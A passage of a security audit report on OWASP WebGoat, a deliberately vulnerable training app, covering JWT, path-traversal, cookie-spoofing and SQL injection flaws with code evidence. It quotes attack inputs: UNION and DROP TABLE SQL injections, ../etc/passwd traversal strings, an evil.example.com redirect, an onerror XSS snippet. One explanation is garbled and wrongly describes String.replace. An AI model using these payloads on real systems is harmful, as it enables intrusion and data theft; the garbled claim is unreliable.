- **Explanation**: In `newToken`, an expired access token does not cause rejection — the `ExpiredJwtException` is caught and the `user` claim is extracted from the expired token anyway. A client presenting a long-expired JWT together with a (stolen or intercepted) refresh token receives a brand-new access token for that user. Expiry enforcement is effectively bypassed on the refresh path, extending the window in which stolen credentials can be replayed.

### [MEDIUM] Access tokens issued with no expiration
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:70-74`
- **CWE**: CWE-613
- **Evidence**:
```java
    String token =
        Jwts.builder()
            .setIssuedAt(new Date(System.currentTimeMillis() + TimeUnit.DAYS.toDays(10)))
            .setClaims(claims)
            .signWith(io.jsonwebtoken.SignatureAlgorithm.HS512, JWT_PASSWORD)
            .compact();
```
- **Explanation**: `setIssuedAt(...)` is used where `setExpiration(...)` was intended. The resulting JWT has no `exp` claim, so it never expires (the "issued at" date is even set 10 days in the future). Combined with the parser at line 91, which only fails on `ExpiredJwtException`/`JwtException`, any leaked token remains valid for the `checkout` endpoint indefinitely, and there is no revocation mechanism, making token theft a permanent compromise.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java

### [HIGH] Hardcoded low-entropy JWT signing secret enabling token forgery
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:34-38`
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-326 (Inadequate Encryption Strength)
- **Evidence**:
```java
public static final String[] SECRETS = {
  "victory", "business", "available", "shipping", "washington"
};
public static final String JWT_SECRET =
    TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)]);
```
- **Explanation**: The HMAC-SHA256 signing key used to protect the JWT is nothing more than a Base64 encoding of one of five hardcoded English dictionary words. An attacker who obtains a single token (e.g., from `GET /JWT/secret/gettoken`) can perform a trivial offline dictionary/brute-force attack against the HS256 signature to recover the secret. With the secret known, the attacker can forge arbitrary tokens — including setting the `username` claim to `WebGoat` and any claims they like (e.g., elevated `Role`) — and have them accepted by the `login` endpoint at line 63, resulting in complete authentication/authorization bypass. Additionally, seeding the secret selection with an unseeded `new Random()` provides no cryptographic randomness. A real implementation should use a cryptographically random key of at least 256 bits for HS256, stored in a secure configuration source.

### [LOW] Reflection of internal exception messages to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:77`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```java
} catch (Exception e) {
  return failed(this).feedback("jwt-invalid-token").output(e.getMessage()).build();
}
```
- **Explanation**: The raw exception message from the JWT parser is returned verbatim in the HTTP response for any attacker-supplied `token` value. Parsing untrusted tokens can raise library-internal messages (header details, parsing internals, class names), giving an attacker implementation details useful for probing the token-validation logic. Error responses should be generic and the detailed cause logged server-side only.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java

### [HIGH] Hardcoded JWT signing key allows token forgery
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:56`
- **CWE**: CWE-798
- **Evidence**:
```java
public static final String JWT_PASSWORD = TextCodec.BASE64.encode("victory");
```
- **Explanation**: The HMAC signing key used for all JWTs is a hardcoded, publicly visible constant (`Base64("victory")`) compiled into the source. Anyone with access to the code (or who guesses/brute-forces the low-entropy secret) can forge arbitrary tokens. This is directly exploitable in `resetVotes` (line 200-207), where an attacker crafts a token with `"admin": "true"` and any valid `user` claim to pass signature verification and the admin check, gaining admin-level actions (resetting votes). The same forged token also grants full user privileges in `getVotes` and `vote`. Impact: complete bypass of token-based authorization.

### [HIGH] Authentication without password and broken user validation
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:110-114`
- **CWE**: CWE-287
- **Evidence**:
```java
public void login(@RequestParam("user") String user, HttpServletResponse response) {
    if (validUsers.contains(user)) {
      Claims claims = Jwts.claims().setIssuedAt(Date.from(Instant.now().plus(Duration.ofDays(10))));
      claims.put("admin", "false");
      claims.put("user", user);
```
- **Explanation**: The login endpoint issues a signed access token based solely on a `user` request parameter — no password or credential check exists (missing authentication). Additionally, `validUsers.contains(user)` is a substring check against `"TomJerrySylvester"`, so an attacker can log in as any substring such as `om`, `Jerry`, or even `S` instead of the exact usernames. Impact: unauthenticated attackers obtain valid signed session tokens for arbitrary accounts. The token also has no `exp` claim (and an `iat` set 10 days in the future), so issued tokens never expire.

### [LOW] Session cookie set without HttpOnly and Secure flags
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:120-121`
- **CWE**: CWE-1004
- **Evidence**:
```java
Cookie cookie = new Cookie("access_token", token);
response.addCookie(cookie);
```
- **Explanation**: The `access_token` cookie — which functions as the authentication/session credential — is created with default settings, so it lacks the `HttpOnly` flag (readable by JavaScript via `document.cookie`) and the `Secure` flag (transmitted over plain HTTP). If any XSS exists in the application, an attacker can exfiltrate the bearer JWT; over unencrypted connections the token can be intercepted. Impact: increased likelihood of session token theft.

## src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java

### [HIGH] SQL Injection in JWT `kid` header lookup
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:76`
- **CWE**: CWE-89
- **Evidence**:
```
final String kid = (String) header.get("kid");
try (var connection = dataSource.getConnection()) {
  ResultSet rs =
      connection
          .createStatement()
          .executeQuery(
              "SELECT key FROM jwt_keys WHERE id = '" + kid + "'");
```
- **Explanation**: The `kid` (key ID) value is taken directly from the attacker-controlled JWT header and concatenated into a SQL query without parameterization or sanitization. An attacker who can submit a token to `/JWT/kid/delete` controls the full `kid` string, so they can inject SQL (e.g., a `UNION SELECT` to return a key value they know, or crafting the query so a chosen row is returned). Because the resolved key bytes are used to verify the token signature, an attacker can force the parser to resolve a signing key of their choosing (e.g., injecting a row containing a Base64 key they generated, or exploiting that the query returns attacker-influenced data), sign a forged JWT with `username: Tom` using that key, and bypass signature verification entirely — achieving authentication bypass in the vote-reset flow. A `PreparedStatement` with `?` parameter binding would eliminate this. Note also that on `SQLException`, the raw database error message is returned to the user (`failed(this).output(errorMessage[0]).build()`), which facilitates exploitation via error-based SQL injection and constitutes an information disclosure weakness.

## src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java

### [MEDIUM] Cleartext credentials written to application logs
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java:31-33`
- **CWE**: CWE-532
- **Evidence**:
```java
this.password = UUID.randomUUID().toString();
log.info(
    "Password for Admin: {}",
    Base64.getEncoder().encodeToString(password.getBytes(StandardCharsets.UTF_8)));
```
- **Explanation**: The constructor generates an administrative credential and logs it to the application log. Although Base64 is used, it is not encryption — anyone with access to log files (log aggregation systems, CI logs, support staff, an attacker who achieved log reading via another flaw such as path traversal or log-poisoning/SSRF-to-log) can trivially decode it and obtain the Admin password. This is the classic "log bleeding" weakness: secrets leak through logging infrastructure where access controls are typically weaker than those protecting the credential store. The password should never be written to logs in any encoding; if the lesson requires the secret to be discoverable via logs, this should be sandboxed to the lesson scope and not use a real authentication pattern.

## src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java

### [MEDIUM] Log/HTML injection via unsanitized user input (log spoofing)
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java:23-32`
- **CWE**: CWE-117
- **Evidence**:
```java
public AttackResult completed(@RequestParam String username, @RequestParam String password) {
  if (Strings.isEmpty(username)) {
    return failed(this).output(username).build();
  }
  username = username.replace("\n", "<br/>");
  if (username.contains("<p>") || username.contains("<div>")) {
    return failed(this).output("Try to think of something simple ").build();
  }
  if (username.indexOf("<br/>") < username.indexOf("admin")) {
    return success(this).output(username).build();
  }
```
- **Explanation**: The raw, attacker-controlled `username` parameter is accepted and reflected back in the response `output` after only a newline-to-`<br/>` substitution and a trivial blacklist check for `<p>`/`<div>`. Newline injection allows an attacker to forge additional, seemingly authentic log lines (the classic log-spoofing attack — e.g. injecting `2024-01-01 INFO User admin logged in successfully` as a fake entry), corrupting audit trails and potentially misleading forensic analysis or downstream log-parsing/SIEM systems. Because the only neutralization is a newline replacement plus a two-tag blacklist, arbitrary other markup (e.g. `<img src=x onerror=...>`, `<script>` depending on how the client renders the output) passes through unescaped into the response, enabling HTML injection in any consumer that renders the `output` field as HTML. Robust mitigation requires escaping/encoding all user-supplied data before it reaches log storage or HTML output, not blacklisting individual tags.

## src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java

### [HIGH] Exposure of password-derived hash via serializable DTO field
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java:18`
- **CWE**: CWE-200 (Exposure of Sensitive Information to an Unauthorized Actor)
- **Evidence**:
```
@Getter
public class DisplayUser {
  ...
  private String userHash;
  ...
  this.userHash = genUserHash(user.getUsername(), user.getPassword(), passwordSalt);
```
- **Explanation**: `DisplayUser` is explicitly a view/DTO object ("intended to provide a display version of WebGoatUser for admins") and exposes `userHash` via the Lombok `@Getter`. Because the hash is deterministically derived directly from the user's real password, any response or log that serializes this object (e.g., JSON API response for the admin user-listing endpoint) leaks a value that can be verified against guesses offline. Anyone who can view the admin user listing obtains a per-user password oracle; combined with the weak hashing below, passwords can be cracked offline, leading to account takeover.

### [MEDIUM] Password hash computed with fast unsalted-per-user SHA-256 and predictable static salt
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java:31-38`
- **CWE**: CWE-916 (Use of Password Hash With Insufficient Computational Effort) / CWE-759 (Use of a One-Way Hash without a Salt)
- **Evidence**:
```
MessageDigest md = MessageDigest.getInstance("SHA-256");
// salting is good, but static & too predictable ... short too for a salt
String salted = password + passwordSalt + username;
byte[] hash = md.digest(salted.getBytes(StandardCharsets.UTF_8));
return Base64.getEncoder().encodeToString(hash);
```
- **Explanation**: The credential hash uses a single fast SHA-256 digest with no work factor (not bcrypt/Argon2/PBKDF2), and the salt is a static, short, predictable value shared across users (the code comment itself acknowledges this). Since the hash is exposed through the `userHash` getter (see previous finding), an attacker can brute-force or dictionary-attack it at billions of guesses per second; the static salt additionally enables precomputed/rainbow-table attacks and identical passwords across users yield identical hashes. This makes offline password recovery of the exposed hashes trivially practical.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java

### [LOW] Hardcoded predictable password salt
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java:14-15`
- **CWE**: CWE-760
- **Evidence**:
```
public static final String PASSWORD_SALT_SIMPLE = "DeliberatelyInsecure1234";
public static final String PASSWORD_SALT_ADMIN = "DeliberatelyInsecure1235";
```
- **Explanation**: The class defines hardcoded, static salt constants used for password hashing. If these values are used to derive password hashes (as the naming indicates), any attacker with access to the source code or the compiled artifact knows the salt for every user. Static, predictable salts defeat their purpose: identical passwords across users hash identically, enabling rainbow-table or precomputation attacks against leaked hashes. Since the salt is embedded in the shipped binary rather than generated per-user, it must be treated as attacker-known. Impact is limited in this standalone lesson context (the values are intentionally insecure for training purposes), hence LOW severity, but in a production system the same pattern would allow offline password cracking of any leaked hash database.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java

### [HIGH] Missing function-level access control on user administration endpoints
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:33-59, 76-88`
- **CWE**: CWE-862 (Missing Authorization)
- **Evidence**:
```java
@GetMapping(path = {"access-control/users"})
public ModelAndView listUsers() {
  ...
  List<User> allUsers = userRepository.findAllUsers();
  ...
}

@GetMapping(
    path = {"access-control/users"},
    consumes = "application/json")
@ResponseBody
public ResponseEntity<List<DisplayUser>> usersService() {
  return ResponseEntity.ok(
      userRepository.findAllUsers().stream()
          .map(user -> new DisplayUser(user, PASSWORD_SALT_SIMPLE))
          .collect(Collectors.toList()));
}

@PostMapping(
    path = {"access-control/users", "access-control/users-admin-fix"},
    consumes = "application/json",
    produces = "application/json")
@ResponseBody
public User addUser(@RequestBody User newUser) {
  try {
    userRepository.save(newUser);
    return newUser;
  ...
}
```
- **Explanation**: None of these endpoints perform any authorization check (contrast with `usersFixed`, which verifies `currentUser.isAdmin()`). Any authenticated user — regardless of role — can invoke `GET /access-control/users` (both the HTML view and the JSON service) to enumerate every user in the system, and can invoke `POST /access-control/users` to create arbitrary new accounts. The `addUser` endpoint additionally binds the request body directly to the persisted `User` entity, so an attacker can supply fields such as `admin=true` in the JSON payload (mass assignment, CWE-915) to self-register an administrator. The fixed endpoint `/access-control/users-admin-fix` is also reachable via the same `@PostMapping` mapping and is protected only on the GET path, so an attacker can still create users through it. Impact: unauthorized disclosure of user data and complete privilege escalation to admin.

### [MEDIUM] User password hashes exposed in API responses using a hardcoded static salt
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:43, 57`
- **CWE**: CWE-759 (Use of a One-Way Hash without a Salt) / CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```java
displayUsers.add(new DisplayUser(user, PASSWORD_SALT_SIMPLE));
...
.map(user -> new DisplayUser(user, PASSWORD_SALT_SIMPLE))
```
- **Explanation**: `PASSWORD_SALT_SIMPLE` is a compile-time constant imported from `MissingFunctionAC`, i.e., a hardcoded secret shipped with the application. `DisplayUser` uses it to derive the password material that is included in the user listing returned to any caller (the endpoint has no authorization check, see above). Since the salt is static and publicly known from the source, an attacker who retrieves the user list can crack the password hashes offline (e.g., with rainbow tables precomputed for that salt or brute force), recovering other users' credentials. Combined with the missing access control, this leads directly to account takeover.

## src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java

### [MEDIUM] Open Redirect via unvalidated user-supplied URL
- **File**: `src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java:19-21`
- **CWE**: CWE-601
- **Evidence**:
```java
@GetMapping("/OpenRedirect/realRedirect")
public ModelAndView real(@RequestParam("url") String url) {
  // Intentionally vulnerable: no validation
  return new ModelAndView("redirect:" + url);
}
```
- **Explanation**: The `url` request parameter is concatenated directly into the Spring `redirect:` view name with no validation, allow-listing, or scheme check. An attacker can craft a link such as `/OpenRedirect/realRedirect?url=https://evil.example.com/phish` (or a protocol-relative URL like `url=//evil.example.com`) and distribute it to victims. When the victim clicks it, the server responds with a `302` redirect originating from the trusted application's domain to the attacker-controlled site, which is commonly abused for phishing, malware delivery, and to lend credibility to malicious links (e.g., in OAuth/token-leakage flows where a redirect is used to bounce users or leak fragments). Impact is limited to user redirection rather than direct server compromise, hence MEDIUM.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java

### [HIGH] Path Traversal in File Upload Handling
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java:39-44`
- **CWE**: CWE-22
- **Evidence**:
```java
@PostMapping(
    value = "/PathTraversal/profile-upload",
    consumes = ALL_VALUE,
    produces = APPLICATION_JSON_VALUE)
@ResponseBody
public AttackResult uploadFileHandler(
    @RequestParam("uploadedFile") MultipartFile file,
    @RequestParam(value = "fullName", required = false) String fullName,
    @CurrentUsername String username) {
  return super.execute(file, fullName, username);
}
```
- **Explanation**: The endpoint accepts an uploaded file and an attacker-controlled `fullName` parameter and passes both, completely unsanitized, to `execute()`. There is no validation or canonicalization of the filename (e.g., `file.getOriginalFilename()`) or of `fullName` anywhere in this handler — no stripping of `../` sequences, no check against a whitelist of safe characters, and no verification that the resulting write path stays within the intended upload directory (`webGoatHomeDirectory`). An attacker can supply a `fullName` such as `../../../../../etc/passwd` or a multipart filename like `..%2F..%2Fwebgoat.sh` to traverse out of the intended storage directory and write arbitrary files to locations writable by the WebGoat process. Depending on the runtime environment, this can lead to overwriting configuration files, writing into web-served directories, or achieving remote code execution (e.g., overwriting startup scripts or classpath resources). The companion `getProfilePicture` endpoint, which serves files from the same directory based on the username, indicates the file path is constructed from user-influenced values, confirming the traversal sink.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java

### [HIGH] Path Traversal — arbitrary file write via unsanitized `fullName`
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:51`
- **CWE**: CWE-22
- **Evidence**:
```java
var uploadedFile = new File(uploadDirectory, fullName);
uploadedFile.createNewFile();
FileCopyUtils.copy(file.getBytes(), uploadedFile);

if (attemptWasMade(uploadDirectory, uploadedFile)) {
  return solvedIt(uploadedFile);
}
```
- **Explanation**: `fullName` is fully attacker-controlled and is concatenated into a `File` path without any sanitization or canonicalization check *before* the file is written. An attacker can supply `fullName = "../../../etc/passwd"` (or `..\\..\\..\\webapps\\app\\shell.jsp`, `~/.ssh/authorized_keys`, etc.) so that `new File(uploadDirectory, fullName)` resolves outside the per-user upload directory. The file is created and the uploaded bytes are written at the traversed location (lines 51–53) — the `attemptWasMade()` canonical-path check happens only *after* the write, so the malicious payload has already landed by the time the traversal is detected. This yields arbitrary file write with the privileges of the application user, which commonly escalates to remote code execution (e.g., overwriting configuration, cron entries, or deployable web content) or destruction of arbitrary files (`createNewFile` on an existing path followed by an overwrite of its contents). Note that the file name is not normalized either; `FilenameUtils.getName()` or an equivalent canonical-path containment check before writing would be required to prevent this.

### [LOW] Extension allowlist bypass — wrong file read in `getProfilePictureAsBase64`
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:112`
- **CWE**: CWE-22
- **Evidence**:
```java
.filter(file -> FilenameUtils.isExtension(file.getName(), List.of("jpg", "png")))
.findFirst()
.map(
    file -> {
      try (var inputStream = new FileInputStream(profileDirectoryFiles[0])) {
```
- **Explanation**: The stream filters directory entries to `jpg`/`png` files, but the code then reads `profileDirectoryFiles[0]` (the first entry in arbitrary directory order) instead of the filtered `file`. This bypasses the extension allowlist: any file present in the user's upload directory (which is populated via the unsanitized upload in `execute()`) can be returned to the client regardless of its extension. Impact is limited here because the response content type is forced to `image/jpeg` and the directory is per-user, but it defeats the intended file-type restriction and can serve attacker-chosen content from disk.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java

### [HIGH] Path traversal via naive blacklist sanitization of filename
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java:43`
- **CWE**: CWE-22
- **Evidence**:
```java
return super.execute(file, fullName != null ? fullName.replace("../", "") : "", username);
```
- **Explanation**: The only protection against path traversal for the user-controlled `fullNameFix` parameter is a single, non-repeating removal of the literal string `../`. This blacklist filter is trivially bypassed:

1. **Non-recursive removal bypass**: Java's `String.replace` removes only the first occurrence (per the intended lesson design, the check runs once). An input like `..../` or `....//` collapses back into `../` after the single replacement (e.g. `....//` → `..//` → wait, `..../` → the inner `../` is stripped leaving `../`). An attacker uploads a file with `fullNameFix=..../profile` and the resulting value passed to `super.execute(...)` is `../profile`, escaping the upload directory.
2. **Windows separator bypass**: On Windows deployments, `..\` is a valid path separator and is not filtered at all, so `fullNameFix=..\..\secret.txt` traverses directly.

The upload destination directory is controllable by the attacker, so arbitrary files can be written outside the intended profile directory (e.g. overwriting files or planting files in other users' profile locations, since the base class resolves the target path from this value). Impact: arbitrary file write within the application server's permissions, potentially leading to remote code execution (e.g. overwriting configuration or web-shell placement depending on deployment). The correct fix is to normalize the path and verify it resolves inside the intended base directory (canonicalization + `startsWith` check, or using an allowlist of filenames), not a string blacklist.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java

### [HIGH] Path Traversal in profile picture retrieval bypassed by URL-encoding
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:99-101`
- **CWE**: CWE-23 (Relative Path Traversal) / CWE-22
- **Evidence**:
```java
var queryParams = request.getQueryString();
if (queryParams != null && (queryParams.contains("..") || queryParams.contains("/"))) {
  return ResponseEntity.badRequest()
      .body("Illegal characters are not allowed in the query params");
}
try {
  var id = request.getParameter("id");
  var catPicture =
      new File(catPicturesDirectory, (id == null ? RandomUtils.nextInt(1, 11) : id) + ".jpg");
```
- **Explanation**: The filter inspects the *raw* query string (`request.getQueryString()`), but the `id` parameter is later obtained with `request.getParameter("id")`, which performs URL-decoding. An attacker simply percent-encodes the traversal sequence so the raw string contains neither `..` nor `/`, e.g.:

  `GET /PathTraversal/random-picture?id=%2e%2e%2f%2e%2e%2fpath-traversal-secret`

  The decoded `id` becomes `../../path-traversal-secret`, so `new File(catPicturesDirectory, id + ".jpg")` resolves outside `catPicturesDirectory` (two directories up, where `initAssignment()` writes `path-traversal-secret.jpg`), and the file's contents are returned to the attacker. This is a classic decode-after-validation flaw: the blacklist check is applied to a different representation of the input than the one actually used to build the path. Impact: reading files outside the intended directory (any file whose name allows the appended `.jpg`, including the secret file), defeating the intended access restriction on that content. The fix is to validate the *decoded* parameter and/or normalize the resulting path (`toPath().normalize()`) and verify it remains within `catPicturesDirectory`, or use an allow-list of permitted file names.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java

### [HIGH] Zip Slip – Arbitrary file write via unsanitized ZIP entry names
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:79-81`
- **CWE**: CWE-22 (Path Traversal) / CWE-409 (Improper Handling of Highly Compressed Data / ZIP bomb extraction path)
- **Evidence**:
```java
ZipEntry e = entries.nextElement();
File f = new File(tmpZipDirectory.toFile(), e.getName());
InputStream is = zip.getInputStream(e);
Files.copy(is, f.toPath(), StandardCopyOption.REPLACE_EXISTING);
```
- **Explanation**: The ZIP entry name (`e.getName()`) is used unvalidated to build the extraction destination. A malicious archive containing entries with names like `../../../../../../../etc/passwd` (or `..\..\..\webapps\app.jsp` on Windows) causes `Files.copy` to write outside `tmpZipDirectory` to any path the application process can access. Since `Files.copy` is called with `REPLACE_EXISTING`, an attacker can overwrite existing files (e.g., configuration files, cron jobs, webapp files) with attacker-controlled content, leading to remote code execution or full server compromise. The fix is to canonicalize the destination path and verify it starts with the target extraction directory before writing.

### [MEDIUM] Path traversal in uploaded file name written to temporary directory
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:72-73`
- **CWE**: CWE-22
- **Evidence**:
```java
var uploadedZipFile = tmpZipDirectory.resolve(file.getOriginalFilename());
FileCopyUtils.copy(file.getBytes(), uploadedZipFile.toFile());
```
- **Explanation**: `file.getOriginalFilename()` is client-controlled and is resolved against the temporary directory without validation. A filename such as `../../../../tmp/evil.zip` causes the uploaded archive contents to be written outside the temp directory (and the `.zip` extension check on line 58 only inspects the raw original filename, which traversal sequences don't affect). This allows an attacker to plant arbitrary files at chosen filesystem locations. Use a server-generated filename (e.g., `Files.createTempFile`) and store the original name only for display.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java

### [HIGH] Authentication bypass via unsigned, predictable session cookie (cookie spoofing)
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:73,87-98`
- **CWE**: CWE-347 (Improper Verification of Cryptographic Signature) / CWE-565
- **Evidence**:
```java
String newCookieValue = EncDec.encode(lowerCasedUsername);
...
private AttackResult cookieLoginFlow(String cookieValue) {
  String cookieUsername;
  try {
    cookieUsername = EncDec.decode(cookieValue).toLowerCase();
  } catch (Exception e) {
    return failed(this).output(e.getMessage()).build();
  }
  if (users.containsKey(cookieUsername)) {
    if (cookieUsername.equals(ATTACK_USERNAME)) {
      return success(this).build();
    }
```
- **Explanation**: The `spoof_auth` cookie is the sole authentication token, but it is only *encoded* (`EncDec.encode`), not signed or encrypted with any per-user secret. Encoding is deterministic, so anyone who obtains a valid cookie (it is even echoed back in the `output` at line 80) can decode it, recover the plaintext username, re-encode the value with the target username `tom`, and replay the cookie. `cookieLoginFlow` then treats the decoded value as authenticated identity and grants success, i.e., full authentication/authorization bypass as an arbitrary user without knowing their password.

### [LOW] Reflection of raw exception message to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:93`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```java
} catch (Exception e) {
  // for providing some instructive guidance, we won't return 4xx error here
  return failed(this).output(e.getMessage()).build();
}
```
- **Explanation**: Internal exception messages from the decode routine are returned verbatim in the HTTP response. An attacker can probe the endpoint with malformed cookie values to harvest implementation details (encoder internals, stack-derived messages) that aid in crafting a forged cookie for the bypass above.

### [LOW] Hardcoded plaintext credentials
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:37-38`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```java
private static final Map<String, String> users =
    Map.of("webgoat", "webgoat", "admin", "admin", ATTACK_USERNAME, "apasswordfortom");
```
- **Explanation**: Credentials, including for the `admin` account, are hardcoded in source in plaintext. Anyone with access to the source or the compiled artifact (decompilation) recovers valid logins and can authenticate through `credentialsLoginFlow`, bypassing any external identity controls.

### [LOW] Session cookie missing HttpOnly flag
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:74-76`
- **CWE**: CWE-1004 (Sensitive Cookie Information Without the 'HttpOnly' Cookie Flag)
- **Evidence**:
```java
Cookie newCookie = new Cookie(COOKIE_NAME, newCookieValue);
newCookie.setPath("/WebGoat");
newCookie.setSecure(true);
response.addCookie(newCookie);
```
- **Explanation**: The authentication cookie is marked `Secure` but not `HttpOnly`, so it is readable by JavaScript. Any XSS on the `/WebGoat` path lets an attacker steal the `spoof_auth` cookie and replay it to impersonate the victim (trivially effective here since the token is a static, non-expiring encoded username with no server-side session binding or expiration).

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java

### [HIGH] Cookie value protected by trivially reversible encoding (weak obfuscation instead of cryptographic protection)
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:20-40`
- **CWE**: CWE-327
- **Evidence**:
```
    // PoC: weak encoding method

    private static final String SALT = RandomStringUtils.randomAlphabetic(10);
    ...
    String encoded = value.toLowerCase() + SALT;
    encoded = revert(encoded);
    encoded = hexEncode(encoded);
    return base64Encode(encoded);
```
- **Explanation**: The "protection" of the cookie value is only a chain of reversible transformations (append salt → reverse → hex → Base64). This is encoding, not encryption or a MAC, so anyone with a single legitimate cookie can forge arbitrary cookie values without ever knowing the salt: Base64-decode and hex-decode the stolen cookie, reverse it to obtain `value + salt`; since the attacker learns `value` from decoding, they can strip it to recover `salt` (and its reversed form), then construct a new cookie for any chosen `value'` as `base64(hex(reverse(value' + salt)))`. An attacker can thus spoof another user's identity or manipulate cookie-backed authorization state. Impact: complete cookie tampering / session/identity spoofing wherever `encode`/`decode` are used for integrity or identity checks. The fix is to use an authenticated encryption scheme or an HMAC (e.g., AES-GCM or HMAC-SHA256 with a server-side secret key) rather than reversible obfuscation.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java

### [HIGH] SQL Injection via string-concatenated user input
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:54`
- **CWE**: CWE-89
- **Evidence**:
```java
query = "SELECT * FROM user_data WHERE last_name = '" + accountName + "'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The user-supplied request parameter `userid_6a` (line 44) is concatenated directly into the SQL statement (line 54) and executed with `Statement.executeQuery()` (line 72) instead of a parameterized `PreparedStatement`. An attacker can submit arbitrary SQL through the `POST /SqlInjectionAdvanced/attack6a` endpoint — e.g. `Smith' UNION SELECT userid, user_name, password, cookie, cookie, cookie, userid FROM user_system_data --` — to extract data from other tables (the code even verifies exfiltration of the `dave` / `passW0rD` rows at line 104), or modify query logic to read data the account should not access. Depending on the privileges of the database user, stacked or error-based techniques may allow broader data access. Error handlers (lines 58, 90) also echo the raw query and the driver's exception message back to the client, which aids exploitation and discloses internal details.

**Note**: This is an *intentionally* vulnerable lesson endpoint in OWASP WebGoat, where the SQL injection is the training objective. The correct remediation pattern for this codebase (used elsewhere in WebGoat's secured examples) is a `PreparedStatement` with a bound parameter — it should never be deployed outside the isolated training context.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java

### [HIGH] SQL Injection via string concatenation in user-controlled query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:49`
- **CWE**: CWE-89
- **Evidence**:
```java
public AttackResult completed(@RequestParam String action_string) {
  return injectableQueryAvailability(action_string);
}
...
String query = "SELECT * FROM access_log WHERE action LIKE '%" + action + "%'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The HTTP request parameter `action_string` is concatenated directly into a SQL SELECT statement and executed via `statement.executeQuery()`. An attacker can POST an arbitrary value to `/SqlInjection/attack10`, e.g. `action_string=' OR '1'='1` to dump all rows of `access_log`, or use UNION-based payloads (e.g. `%' UNION SELECT ... --`) to read data from other tables in the database, since no parameterization (`PreparedStatement`) or input sanitization is applied. Additionally, the raw `SQLException` message is reflected back to the user (lines 79–81), which facilitates error-based SQL injection and may leak internal database details. The lesson's intended "success" path is dropping the `access_log` table, meaning attackers can also execute destructive DDL through this injection point (depending on the database user's privileges, e.g. `'; DROP TABLE access_log --` on databases that allow multi-statement execution).

Note: this file is part of OWASP WebGoat, where the injection is an intentionally planted lesson vulnerability; it is nonetheless a real, exploitable SQL injection in the deployed application.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java

### [HIGH] SQL Injection via unsanitized string concatenation into PreparedStatement
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:45`
